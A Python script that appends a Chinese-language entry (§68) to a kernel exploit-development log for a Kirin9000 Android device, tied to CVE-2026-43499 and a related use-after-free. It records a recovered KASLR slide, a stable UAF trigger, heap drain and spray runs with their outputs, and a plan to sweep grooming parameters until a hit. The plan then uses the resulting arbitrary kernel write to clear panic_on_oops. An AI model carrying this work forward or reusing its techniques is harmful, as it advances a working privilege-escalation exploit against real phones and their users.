#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §68: the 98260 free-iteration loop verified on the current boot."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
## §68 第 68 轮：98260 的自由迭代回路已在本 boot 验证

### 68.1 slide 与触发都通

```
python _work/py/get_slide.py
  samples=512 unique=512 min=0xffffffd6c788d488 max=0xffffffd6c9e8582c
  slide=0x16b7880000  text=0xffffffd6c7880000
  … do_task_stat+0x520 / avc_lookup+0x48 / el0_svc_common+0x30 …
```

512 个样本全部落在已知符号 ≤0x2000 偏移内 ⇒ slide 可信；每重启必须重解。

```
/data/local/tmp/t98260 --slide 16b7880000 --dry --rounds 5
  round3: zombie held, k_itimer freed, node still queued (UAF armed)
  round5: zombie held, k_itimer freed, node still queued (UAF armed)
```

触发 **5/5 稳定**，与 README §1.5 一致。

### 68.2 关键：失手不花钱（这是可以"扫参数"的前提）

```
/data/local/tmp/t98260 --slide 16b7880000 --rounds 2 --target addr:0x1 --drain --spray
  round1: window prefill[2019..2047] + push[0..28], 14 spaced chunks
  round1: 128ms 窗口: posix 156 -> 145, kmalloc256 180 -> 184 (new 4), msf got=397
  round1: reaped -- erase fired
  boot_id after : ada4c016-…   ← 设备存活
```

`--target addr:0x1` 是"命中必崩"的判据；两轮下来**设备不崩**⇒ 未命中，
且**没有付出任何代价**。于是：

* 一次实验 ≈ 2 秒（含 drain+spray+reap），而不是 43499 的 ~40 秒 + 可能重启；
* 命中才崩，正好当 oracle；
* ⇒ 可以把"页回收"当成一个**可扫的参数空间**（`--prefill` / `--refill` /
  `--msf-*` / `--pre-pressure` / `--retake` / `--tail` / `--rcu` / `--stages`），
  用轮数换命中，而不是靠推理。

### 68.3 下一轮的具体计划（照 README §2.1.1 落地）

1. **把"活跃 slab 变满→离场→再变空"做成可用参数**：现有 `--refill`
   是按创建序 free，RCU 延迟会打乱顺序；改成"先等 refill 的 RCU 回调落地
   （判据 = `/proc/slabinfo` 的 `posix_timers_cache` slabs 数不再下降），
   再 free prefill"。
2. **扫参数**：固定 `--rounds 8`、`--target addr:0x1`，对
   `prefill ∈ {28k-1} / refill 开关 / msf-stages∈{8,14,20} / pre-pressure∈{0,1}`
   做网格，记录"崩/不崩"；崩一次就说明回收成功，随后换成真目标。
3. 命中后立刻切到真目标 `--target addr:<任意 8 字节对齐的内核地址> --value 0`，
   用它去清 `panic_on_oops`（`0xffffffd6c7880000 + 0x36fd318`，本 boot 的别名），
   再回头把 §60 的 L5 两笔写搬到 43499 上 —— 那时失败就不再致命了。

### 68.4 本轮产物

| 文件 | 内容 |
|---|---|
| `_work/dev/t98260` | 重新构建的 harness（本轮已推到设备并跑通 dry / drain / spray） |
| `_work/dev/perfips` | slide 采样器（本 boot 解出 `0x16b7880000`） |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
